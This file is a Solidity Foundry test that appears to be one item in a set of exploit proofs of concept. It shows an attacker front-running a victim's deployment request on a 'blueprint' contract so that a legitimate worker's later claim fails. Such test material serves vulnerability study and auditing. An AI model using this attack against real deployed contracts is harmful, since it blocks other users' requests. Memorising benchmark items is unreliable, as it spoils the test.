// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        address worker1 = address(0xC0FFEE);
        address worker2 = address(0xDEAD);
        address attacker = address(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 p1 = keccak256("project-1");
        bytes32 p2 = keccak256("project-2");

        vm.startPrank(victim);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(p1, "proposal-1", "url-1");
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(p2, "proposal-2", "url-2");
        vm.stopPrank();

        bytes memory data1 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p1, req1);
        vm.prank(worker1);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), data1);
        assertTrue(okBefore, "legitimate claim before attack failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(p2, req2);

        bytes memory data2 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p2, req2);
        vm.prank(worker2);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), data2);
        assertFalse(okAfter, "legitimate claim after attack succeeded");
    }
}
